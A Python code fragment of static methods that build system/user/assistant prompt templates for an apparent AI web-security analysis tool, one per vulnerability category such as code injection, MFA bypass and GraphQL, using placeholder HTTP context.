        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.CODE_INJECTION_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_business_logic_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.BUSINESS_LOGIC_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_payment_logic_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.PAYMENT_LOGIC_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_file_upload_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.FILE_UPLOAD_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_race_condition_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.RACE_CONDITION_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_authentication_bypass_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.AUTHENTICATION_BYPASS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_mfa_bypass_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.MFA_BYPASS_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_user_enumeration_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.USER_ENUMERATION + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_credential_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.CREDENTIAL_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_deserialization_deep_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.DESERIALIZATION_DEEP + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_prototype_pollution_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.PROTOTYPE_POLLUTION + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_logging_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.LOGGING_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_error_handling_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.ERROR_HANDLING_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_session_fixation_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.SESSION_FIXATION_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_session_puzzling_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.SESSION_PUZZLING + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_clickjacking_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.CLICKJACKING_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_open_redirect_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.OPEN_REDIRECT_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_html_injection_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.HTML_INJECTION_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_css_injection_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.CSS_INJECTION_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_browser_storage_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.BROWSER_STORAGE_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_reverse_tabnabbing_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.REVERSE_TABNABBING + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_web_messaging_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.WEB_MESSAGING_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_api_security_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.API_SECURITY_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_graphql_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.GRAPHQL_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_websocket_analysis_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.WEBSOCKET_ANALYSIS + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    @staticmethod
    def get_recon_fingerprint_template():
        return {"system": AtlasPrompts.SYSTEM_PROMPT, "user": AtlasPrompts.RECON_FINGERPRINT + "\n\n{http_context}", "assistant": "{expected_analysis}"}
    
    
